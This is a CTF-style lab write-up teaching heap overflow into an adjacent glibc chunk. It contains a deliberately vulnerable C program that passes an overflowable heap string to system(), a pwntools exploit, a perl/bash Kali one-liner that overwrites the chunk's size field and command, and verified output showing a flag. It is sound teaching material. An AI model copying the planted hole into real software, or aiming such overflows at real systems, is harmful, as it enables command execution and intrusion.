# Heap overflow (adjacent chunk corruption)

> **Category:** PWN · Heap · **Difficulty:** Beginner → Intermediate · **Owner:** P3 · **Lab demo:** `solves/s12_heap_overflow.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Heap use-after-free (UAF)](../heap-use-after-free/README.md) · [Stack variable overwrite](../stack-variable-overwrite/README.md)
> **Practice first:** exercise P12 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** Writing past the end of a heap buffer corrupts the next chunk: its size field and then its data.
- **Objective:** Overwrite data in the next chunk (a command, a pointer, a flag) while keeping its header sane.
- **Concepts:** Chunk layout, size field with PREV_INUSE bit, allocation order.
- **Typical difficulty:** Beginner → Intermediate.

## Recognition

- `read(0, p, big)` / `strcpy` into a small heap buffer.
- Two allocations made one after the other (adjacent).
- Program prints chunk addresses or uses the second chunk in `system`/a call.

## Prerequisites

- glibc heap basics: `malloc(n)` returns a chunk of size `(n + 8)` rounded up to 16 (min 0x20) with an 8-byte size field before the user data. Freed small chunks go to the per-thread **tcache** (7 per size) as a singly linked list.
- Header of the next chunk: 8-byte size (e.g. `0x21` = 0x20 | PREV_INUSE). Keep it valid if the chunk will be freed later.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| pwndbg `heap` / `bins` / `vis_heap_chunks` | See chunks, tcache and fastbins live | `gdb ./chall` → break after free → `bins` |
| ltrace | See malloc sizes and returned addresses | `ltrace -e malloc ./chall` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- Kali solutions build each payload with one `perl -e 'print pack("Q<", …)'` call: a payload split over several writes can be read in pieces by `read()`.

## Solving workflow

1. Find the overflowing buffer and what follows it on the heap.
2. Distance = second pointer − first pointer (print or debug).
3. Padding to the next chunk's size field, rewrite the size unchanged, then the new data.

**If that fails:**
- Overwrite the size field instead (bigger chunk → overlapping chunks after free/realloc).
- Overwrite a freed neighbour's next pointer → tcache poisoning.

## Worked example (verified in the local lab)

The program allocates a 24-byte name and then a command buffer run with `system()`; `read` accepts 128 bytes into the name.

Challenge files (`public/12/`): `12_heap_overflow.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/12_heap_overflow.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/12_heap_overflow.c`_

```c
#include "common.h"
/* Heap overflow: the name buffer (24 bytes) is followed on the heap by a command string that is run with
   system(). read() accepts 128 bytes, so the name can overflow across the next chunk's header. */
int main(void) {
    setup();
    char *name = malloc(24);
    char *cmd = malloc(24);
    strcpy(cmd, "date");
    printf("chunks: name=%p cmd=%p (distance %ld)\n", name, cmd, (long)(cmd - name));
    printf("Your name: ");
    read(0, name, 128);                                                            /* BUG */
    printf("Hi %.24s, running scheduled job '%s'\n", name, cmd);
    system(cmd);
    return 0;
}
```
<!-- END lab-source src/12_heap_overflow.c -->

<!-- BEGIN demo-code s12 -->
_File: `challenges/pwn/scripts/lab/solves/s12_heap_overflow.py`_

```python
"""12 Heap overflow: name (24 bytes, 0x20 chunk) is followed by the cmd chunk. Overflow across the
8-byte size field of the next chunk and replace the command string."""
from common import start, step, show, done, find_flag
from pwn import p64

_, io = start("12")
leak = io.recvline().decode().strip()
show("program says", leak)
step("Layout: name[0..23] | next chunk size field (0x21 = 0x20 | PREV_INUSE) | cmd data")
payload = b"A" * 24 + p64(0x21) + b"cat flag.txt\x00"
io.sendafter(b"name: ", payload)
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s12 -->

Output of the verified run:

<!-- BEGIN demo-output s12 -->
```text
$ python3 solves/s12_heap_overflow.py
program says: chunks: name=0x385b62a0 cmd=0x385b62c0 (distance 32)
[*] Layout: name[0..23] | next chunk size field (0x21 = 0x20 | PREV_INUSE) | cmd data
    output: b"Hi AAAAAAAAAAAAAAAAAAAAAAAA, running scheduled job 'cat flag.txt'\nFLAG{overflow_into_the_next_chunk}\n"
[+] FLAG: FLAG{overflow_into_the_next_chunk}
```
<!-- END demo-output s12 -->

**Why it works:** the chunks are 0x20 apart: 24 bytes of name, the 8-byte size field (written back as 0x21), then the command text.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s12 -->
_File: `challenges/pwn/scripts/lab/solves/s12_heap_overflow.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 12 Heap overflow from a Kali terminal: 24 bytes of name, the next chunk's size field (0x21), new command.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=12; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
pk A:24 21 's:cat flag.txt' z:1 | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s12 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s12 -->
```text
$ bash solves/s12_heap_overflow.sh
chunks: name=0x2a3b62a0 cmd=0x2a3b62c0 (distance 32)
Your name: Hi AAAAAAAAAAAAAAAAAAAAAAAA, running scheduled job 'cat flag.txt'
FLAG{overflow_into_the_next_chunk}
[+] FLAG: FLAG{overflow_into_the_next_chunk}
```
<!-- END demo-kali-output s12 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Writing junk into the size field and then crashing in free().
- Forgetting the 8-byte header between user areas.

### Advanced techniques and variations

- Off-by-one NULL byte into the next size (poison null byte) → backward consolidation and overlapping chunks.
- House of Force / Orange on old glibc versions.

## Quick reference

| Clue / situation | First action |
|---|---|
| Two adjacent allocations, long read | Pad + size field + new data |
